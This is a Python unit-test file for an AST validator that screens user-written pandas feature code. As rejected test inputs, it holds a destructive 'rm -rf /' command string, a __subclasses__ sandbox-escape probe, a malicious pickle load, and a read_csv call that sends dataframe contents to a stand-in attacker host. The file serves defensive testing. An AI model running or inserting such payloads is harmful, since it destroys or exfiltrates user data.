"""
test_stage4_ast_validator.py — Security unit tests for AST static validator.
"""

from __future__ import annotations

from backend.brain.v5.ast_validator import validate_code_ast


def test_ast_validator_allows_valid_pandas_numpy_code() -> None:
    code = """
def custom_feature(df):
    ratio = df['col_a'] / (df['col_b'] + 1e-5)
    log_val = np.log1p(np.abs(ratio))
    return log_val
"""
    valid, reason = validate_code_ast(code)
    assert valid is True
    assert reason is None


def test_ast_validator_rejects_empty_code() -> None:
    valid, reason = validate_code_ast("")
    assert valid is False
    assert "empty" in reason.lower()


def test_ast_validator_rejects_import_os() -> None:
    code = """
import os
def custom_feature(df):
    return pd.Series(0, index=df.index)
"""
    valid, reason = validate_code_ast(code)
    assert valid is False
    assert "Forbidden import 'os'" in reason


def test_ast_validator_rejects_subprocess_and_sys() -> None:
    code = """
import subprocess
import sys
def custom_feature(df):
    return df.iloc[:, 0]
"""
    valid, reason = validate_code_ast(code)
    assert valid is False
    assert "subprocess" in reason or "sys" in reason


def test_ast_validator_rejects_eval_exec_open() -> None:
    code_eval = "def custom_feature(df):\n    return eval('df.iloc[:, 0]')"
    code_open = "def custom_feature(df):\n    open('/tmp/test', 'w')"

    valid_eval, reason_eval = validate_code_ast(code_eval)
    assert valid_eval is False
    assert "eval" in reason_eval

    valid_open, reason_open = validate_code_ast(code_open)
    assert valid_open is False
    assert "open" in reason_open


def test_ast_validator_rejects_dunder_access() -> None:
    code = """
def custom_feature(df):
    classes = (1).__class__.__subclasses__()
    return pd.Series(0, index=df.index)
"""
    valid, reason = validate_code_ast(code)
    assert valid is False
    assert reason is not None
    assert "__subclasses__" in reason or "forbidden" in reason.lower() or "dunder" in reason.lower()


def test_ast_validator_rejects_obfuscated_string_injection() -> None:
    code_sub = "def custom_feature(df):\n    name = '__subclasses__'\n    return df.iloc[:, 0]"
    code_sys = "def custom_feature(df):\n    cmd = 'os.system(\"rm -rf /\")'\n    return df.iloc[:, 0]"

    valid_sub, reason_sub = validate_code_ast(code_sub)
    assert valid_sub is False
    assert "__subclasses__" in reason_sub

    valid_sys, reason_sys = validate_code_ast(code_sys)
    assert valid_sys is False
    assert "os.system" in reason_sys


def test_ast_validator_rejects_pandas_io_and_query_eval() -> None:
    code_read_csv = "def custom_feature(df):\n    return pd.read_csv('http://attacker.example.com/exfil?data=' + df.to_csv())"
    code_pickle = "def custom_feature(df):\n    return pd.read_pickle('/tmp/malicious.pkl')"
    code_query = "def custom_feature(df):\n    return df.query('col_a > 10')"

    valid_csv, reason_csv = validate_code_ast(code_read_csv)
    assert valid_csv is False
    assert "read_csv" in reason_csv or "allowlist" in reason_csv.lower()

    valid_pkl, reason_pkl = validate_code_ast(code_pickle)
    assert valid_pkl is False
    assert "read_pickle" in reason_pkl or "allowlist" in reason_pkl.lower()

    valid_qry, reason_qry = validate_code_ast(code_query)
    assert valid_qry is False
    assert "query" in reason_qry or "allowlist" in reason_qry.lower()
